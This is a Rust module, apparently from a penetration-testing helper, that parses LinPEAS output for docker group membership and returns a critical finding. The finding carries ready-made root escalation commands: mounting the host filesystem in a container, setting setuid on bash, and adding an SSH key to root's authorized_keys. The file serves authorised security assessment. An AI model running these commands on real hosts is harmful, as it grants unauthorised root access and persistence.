//! Detect docker group membership for container escape from LinPEAS output.
//!
//! Docker group membership alone is sufficient to escape — no socket check needed.
//! Distinct from docker_sock module which checks for a writable socket file.

use regex::Regex;
use std::sync::OnceLock;

use crate::model::Finding;

fn id_groups_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"(?i)groups=([^\s]+)").unwrap())
}

fn group_name_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"\d+\(([^)]+)\)").unwrap())
}

/// Return True if the current user belongs to the docker group.
pub fn parse_docker_section(section_text: &str) -> bool {
    for line in section_text.lines() {
        let line = line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        if let Some(m) = id_groups_re().captures(line) {
            for c in group_name_re().captures_iter(&m[1]) {
                if c[1].eq_ignore_ascii_case("docker") {
                    return true;
                }
            }
        }
    }
    false
}

pub fn generate_commands() -> Vec<String> {
    vec![
        "docker run --rm -it -v /:/mnt alpine chroot /mnt /bin/sh".to_string(),
        "docker run --rm -v /:/mnt alpine /bin/sh -c 'chmod +s /mnt/bin/bash'".to_string(),
        "/bin/bash -p".to_string(),
        "# Or add SSH key to root:".to_string(),
        "docker run --rm -v /root:/mnt/root alpine sh -c 'mkdir -p /mnt/root/.ssh && cat >> /mnt/root/.ssh/authorized_keys' <<< \"$(cat ~/.ssh/id_rsa.pub)\"".to_string(),
    ]
}

pub fn analyze(section_text: &str) -> Vec<Finding> {
    if !parse_docker_section(section_text) {
        return Vec::new();
    }
    vec![Finding {
        group_name: Some("docker".to_string()),
        severity: "CRITICAL".to_string(),
        ftype: "docker_group".to_string(),
        description: Some("current user is in docker group — container escape to root".to_string()),
        commands: generate_commands(),
        ..Default::default()
    }]
}
